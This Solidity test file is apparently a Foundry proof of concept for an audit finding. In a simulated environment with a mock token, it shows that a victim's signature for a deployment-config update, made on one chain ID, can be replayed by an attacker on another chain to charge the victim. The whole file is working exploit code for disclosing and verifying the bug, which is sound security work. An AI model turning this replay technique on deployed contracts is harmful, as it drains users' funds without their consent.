// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        address worker = address(0xCAFE);

        uint256 updateCost = 100;
        uint256 victimFunds = 1000;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Simulate Base chain for the original signature.
        vm.chainId(8453);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), updateCost);

        mockToken.mint(victim, victimFunds);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, proposal, address(0), url, address(mockToken)
        );

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            pid, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);

        // Replay the Base signature on a different chain ID.
        vm.chainId(1);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, sig
        );

        assertEq(
            mockToken.balanceOf(victim),
            balBefore - updateCost,
            "cross-chain replay did not charge victim"
        );
    }
}
